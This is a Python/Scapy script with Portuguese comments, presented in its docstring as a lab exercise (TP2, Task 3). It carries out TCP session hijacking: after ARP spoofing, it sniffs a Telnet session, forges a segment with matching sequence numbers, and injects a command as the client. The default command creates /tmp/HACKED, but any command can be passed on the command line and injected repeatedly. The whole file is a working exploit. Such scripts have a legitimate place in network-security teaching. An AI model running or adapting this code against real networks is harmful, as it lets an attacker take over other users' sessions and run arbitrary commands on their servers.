#!/usr/bin/env python3
"""Ataque TCP Session Hijacking (TP2, Task 3) para a topologia do TP4.

Já em MITM (ver arp_spoof.py), fareja a sessão Telnet cliente->servidor e injeta
um segmento com um comando, fingindo ser o cliente. Com o seq/ack corretos, o
servidor aceita e executa o comando (demo: cria /tmp/HACKED).

Uso (dentro do container atacante, com o arp_spoof.py a correr noutro terminal):
    python3 /ataques/session_hijack.py --iface eth0 --port 23
"""

from scapy.all import IP, TCP, Raw, sniff, send
import argparse

PORT = 23
COMANDO = "\r touch /tmp/HACKED\r"
injetado = {"feito": False}
MAX = 1


def injetar(pkt):
    if injetado["feito"]:
        return
    if TCP not in pkt or IP not in pkt or Raw not in pkt:
        return

    ip = pkt[IP]
    tcp = pkt[TCP]

    # Só o sentido cliente -> servidor, com dados.
    if int(tcp.dport) != PORT:
        return

    carga = bytes(tcp[Raw].load)
    if not carga:
        return

    novo_seq = tcp.seq + len(carga)

    forjado = (IP(src=ip.src, dst=ip.dst) /
               TCP(sport=tcp.sport, dport=tcp.dport, flags="PA",
                   seq=novo_seq, ack=tcp.ack) /
               Raw(load=COMANDO.encode()))

    send(forjado, verbose=0)
    injetado["feito"] = True
    print("Comando injetado em {}:{} -> {}:{}  seq={}  cmd={!r}".format(
        ip.src, tcp.sport, ip.dst, tcp.dport, novo_seq, COMANDO))


def main():
    global PORT, COMANDO, MAX
    ap = argparse.ArgumentParser(description="TCP Session Hijacking (TP2 Task 3)")
    ap.add_argument("--iface", default="eth0", help="interface de rede")
    ap.add_argument("--port", type=int, default=23, help="porta da sessão (Telnet=23)")
    ap.add_argument("--comando", default=COMANDO,
                    help=r"comando a injetar (default: '\r touch /tmp/HACKED\r')")
    ap.add_argument("--count", type=int, default=1,
                    help="quantas injeções antes de parar (default 1)")
    args = ap.parse_args()

    PORT = args.port
    COMANDO = args.comando
    MAX = args.count

    # Permite mais do que uma injeção, se pedido.
    if MAX != 1:
        injetado["feito"] = False
        contador = {"n": 0}
        orig = injetar

        def injetar_n(pkt):
            if contador["n"] >= MAX:
                return
            antes = injetado["feito"]
            injetado["feito"] = False
            orig(pkt)
            if injetado["feito"]:
                contador["n"] += 1
            injetado["feito"] = contador["n"] >= MAX or antes
        prn = injetar_n
    else:
        prn = injetar

    print("A farejar {} (tcp port {}) à espera da sessão para injetar...".format(
        args.iface, args.port))
    sniff(iface=args.iface, filter="tcp port {}".format(args.port), prn=prn, store=0)


if __name__ == "__main__":
    main()
